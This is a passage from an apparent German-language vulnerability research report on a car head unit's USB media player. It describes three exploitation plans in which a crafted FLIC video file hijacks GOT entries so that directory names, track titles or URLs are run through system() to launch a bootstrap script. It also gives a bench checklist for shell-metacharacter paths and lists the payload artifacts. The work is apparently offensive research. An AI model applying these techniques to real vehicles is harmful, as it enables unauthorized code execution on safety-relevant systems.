6. `CPlaylist::getNextEntry` liefert bei Ein-Track-Playlist wieder Index 0
   (bei mehreren Tracks den naechsten Eintrag). `playTrack` ruft
   `buildCurrentPlayingDirectoryPath` -> `g_uri_unescape_string(URL)`.
7. Der Resolver loest `__libc_system` auf und fuehrt `system(URL)` aus; `x.sh`
   startet den Bootstrap (Status 0 fuer den Rueckgabewert sicherstellen).

Falls der EOS-Pfad zu viele unaufgeloeste Slots trifft: Plan B oder ein
vorheriger "Pre-Warm"-Durchlauf; ggf. das FLIC-File langlebiger machen und
den Stick waehrend der Wiedergabe abziehen.

### Plan B (Fallback): `g_file_test` mit Replug

1. Dieselbe Pfad-/`x.sh`-Vorbereitung.
2. Payload mit `--arm-symbol g_file_test` bauen.
3. Stick einstecken, im Medienbrowser die FLIC-Datei abspielen; das Payload
   armt `g_file_test@got`.
4. Stick abziehen: `CAbstractDevice::onDeviceRemoved` speichert LUM-Zustand
   (`saveLumPlaystate`/`saveLumPlaylist`).
5. Denselben Stick wieder einstecken. `restoreLumPlaylist` findet den
   LUM-Eintrag (DeviceID/Typ), die Playlist und den Current-Track; bei
   Device-Typ 3 ruft es `g_file_test(URL, EXISTS)`.
6. Der Resolver ruft `system(URL)`; `x.sh` startet.
7. Voraussetzungen: `vmostAuxInUSB` bleibt derselbe Prozess ueber den Replug;
   die LUM-Pruefung muss den Eintrag akzeptieren; die zusaetzlichen PLT-Slots
   im LUM-Zweig sollten durch einen vorherigen LUM-Zyklus aufgeloest sein.

### Plan C (Metadaten-Backup): `g_utf8_validate` mit Track-Titel

1. Playlist mit dem FLIC-Track und mindestens einem Nachbar-Track (z.B. MP3)
   mit einem ID3-Titel, der das Kommando enthaelt (beliebige Zeichen erlaubt).
2. Payload mit `--arm-symbol g_utf8_validate` bauen.
3. Nach EOS ruft `MMOnFinishedPlayingTrack` -> `reportNewTrackInfo` fuer den
   Prev-/Next-Track `g_utf8_validate(title.c_str(), -1, 0)`. Der Resolver
   fuehrt `system(title)` aus.
4. Alternativ kann `writeCurrentPlayingDirectoryPath` beim naechsten
   `playTrack` einen Verzeichnisnamen validieren; dieser Traeger hat aber
   keine `/`-Zeichen.

## 7. Offene Punkte / Bench-Checkliste

1. **LUM-/Replug-Verhalten:** Bleibt `vmostAuxInUSB` beim Abziehen/Einstecken
   derselbe Prozess? Ruft `CDeviceManager` `on_device_attached`/`onDeviceRemoved`
   fuer den MSD-Stick? Passt die gespeicherte `DeviceID` beim Replug? Loest
   `restoreLumPlaylist` die `g_file_test`-Calls aus? (Hardware/Service-Test.)
2. **EOS und Auto-Advance:** Ruft `libauxin-player` bei EOS zuverlaessig
   `MMOnFinishedPlayingTrack` auf? Ruft dieses `playTrack(0)` bei einer
   Ein-Track-Playlist? Wie lange dauert die Wiedergabe der 300 Pre-Frames?
3. **Unaufgeloeste PLT-Slots:** Welche der in Abschnitt 5 genannten Slots sind
   im realen Prozess vor dem Patch schon aufgeloest? Das benoetigt einen
   Laufzeit-Trace (qemu/bench, z.B. GOT-Beobachtung oder LD_DEBUG/lazy-binding-
   Trace). Ohne diesen Test ist die Argument-Kontrolle statisch belegt, der
   erfolgreiche Aufruf aber noch nicht.
4. **Indexer und Pfad:** Wird eine `.mp4`-FLIC-Datei unter Verzeichnisnamen mit
   `;`, `$`, `{`, `}`, `#`, Leerzeichen gelistet und ist sie im Medienbrowser
   auswaehlbar/abspielbar? Bleibt die URL roh (keine Prozentkodierung)? Das ist
   die zentrale Bench-Frage fuer den Pfad-Trick.
5. **Mount-Pfad:** Wie lautet der Mount-Pfad genau (`/media/<name>`)?
   Der Wert kommt aus dem D-Bus-Provider, nicht aus `vmostAuxInUSB`; die
   udev-Regel deutet auf manuelles Mounten durch CEConn hin. Fuer den
   generischen Pfad wird der Mount-Name nicht gebraucht.
6. **Dateisystem:** VFAT erlaubt die verwendeten Zeichen; fuehrende/folgende
   Leerzeichen in Komponenten vermeiden. Die konkreten Verzeichnisnamen
   muessen mit `mkdir` auf dem Stick erzeugt und vom Indexer traversiert werden.
7. **Metadaten-Titel:** Werden ID3-/MP4-Titel fuer Nachbar-Tracks vor EOS in
   `CTrackInfo::getTitle` uebernommen? Ist der Titel des FLIC-Files selbst
   beeinflussbar (z.B. ID3v1 am Ende) oder ist ein zweiter Track noetig?
8. **`system`-Semantik:** `x.sh` muss bei Plan A Status 0 liefern; bei Plan B
   idempotent sein (moeglicher Doppelaufruf). Der System-CWD ist wegen fehlender
   `WorkingDirectory`-Angabe in `mm_auxin_usb12.service` voraussichtlich `/`;
   fuer den Pfad-Trick wird das nicht gebraucht, fuer relative Varianten
   (`${PWD}`) ist es zu bestaetigen.
9. **Keine Hardware-Aussage:** Alle Aussagen sind statisch bzw. durch
   Payload-Bau und `sh -n` belegt. Ein echter Lauf auf der HU steht aus.

## 8. Artefakte

- `research/flic-argsite-2026-12-26/REPORT.md` - dieser Bericht.
- `research/flic-argsite-2026-12-26/scripts/check_facts.sh` - reproduzierbare
  Adress-/Relocation-/Payload-Bau-Pruefung.
- `research/flic-argsite-2026-12-26/evidence/facts.txt` - Ergebnis von
  `check_facts.sh` (Hashes, ELF-Fakten, GOT/PLT/n, r2-Xrefs, Fill-Fehler,
  `sh -n`-Tests).
- `research/flic-argsite-2026-12-26/evidence/r2_xrefs.log` - radare2-Xrefs.
- `research/flic-argsite-2026-12-26/evidence/recheck_*.flx` - mit dem aktuellen
  Generator gebaute Resolver-Payloads fuer die drei Ziele.
- `research/flic-argsite-2026-12-26/decompiled/`, `decompiled2/`,
  `decompiled3/` - Ghidra-Decompilate der relevanten Funktionen.
- `research/flic-argsite-2026-12-26/vmost_auxin.asm`,
  `libauxin-mcm.asm` - vollstaendige ARM-Disassemblies.
